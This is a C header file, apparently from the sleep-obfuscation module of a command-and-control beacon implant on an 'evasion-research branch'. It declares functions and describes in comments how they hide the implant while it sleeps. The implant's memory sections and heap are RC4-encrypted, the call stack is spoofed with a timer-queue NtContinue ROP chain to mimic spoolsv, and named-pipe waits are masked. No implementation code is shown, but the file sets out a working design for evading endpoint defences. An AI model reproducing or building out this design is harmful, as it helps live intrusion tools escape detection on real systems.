#pragma once

#include <windows.h>

/* Phase 1 Gen3 sleep chain (evasion-research branch).
 *
 * gen3_sleep(time) replaces the sleep window with:
 *   1a. RC4 (SystemFunction032) encryption of every own-table section range
 *       plus every tracked heap block, with a per-cycle rotated key that
 *       lives on the stack (outside all masked ranges);
 *   1b. callstack spoofing for the whole window - a timer queue ROP chain
 *       (NtContinue x4, CallStackMasker port) backs up the real stack,
 *       overwrites it with a static spoolsv waiting shape, restores it
 *       right before wake, and signals the event the main thread waits on.
 *
 * Returns TRUE if the sleep was served. On any failure GargleSleep falls
 * back (x64: to the official sleepmask-BOF path; x86: to a plain Sleep).
 * x86: 1a only - the same mask, a plain Sleep for the window, the beacon's
 * own stack while it waits (no 1b: that is unwind-info and register ROP).
 */
BOOL gen3_sleep(DWORD time);

/* C-58 BeaconGate: resolve the spoolsv frame table (retaddrs + unwind
 * exact sizes) and the frame size at an arbitrary address. x86: FALSE. */
BOOL g3_gate_frames(unsigned long long retaddr_out[4], unsigned long sizes_out[4]);
BOOL g3_gate_frame_size_at(unsigned long long addr, DWORD * out);

/* snapshot accessor for the BOF-window engine: fills out[] with the same
 * block list gen3_sleep masks (header page + writable non-.text sections +
 * tracked heap, g3 dedup rules) and, when text_span is non-NULL, writes the
 * [RVA, RVA+size) of the first .text section into it. x64 only (the engine
 * that calls it is x64; nothing defines it on x86). */
typedef struct {
	unsigned char * ptr;
	unsigned long   len;
} G3_HEADER_BLOCK;

int g3_snapshot_for_bofwin(G3_HEADER_BLOCK * out, int max, DWORD * text_span);

/* Phase 2 wait-window: masked blocking wait for the pipe channels. Masks
 * every gen3 block, calls ConnectNamedPipe through a pre-resolved pointer
 * (no API between mask and unmask), unmasks, returns TRUE when the wait
 * was served masked (connection established or already connected). No
 * timers - immune to CFG hosts and indefinite by construction. Returns
 * FALSE (caller falls back to the unmasked plan-B wait) when the engine
 * is unavailable. Both arches: no timers in it. */
BOOL gen3_wait_pipe(HANDLE pipe);

/* bisect/acceptance tracing (rounds 12-17): define G3_TRACE to compile the
 * file-logging probes back in; production builds compile them out. */
#if defined(G3_TRACE)
void g3_log(const char * msg, long v);
#else
#define g3_log(msg, v) ((void)0)
#endif
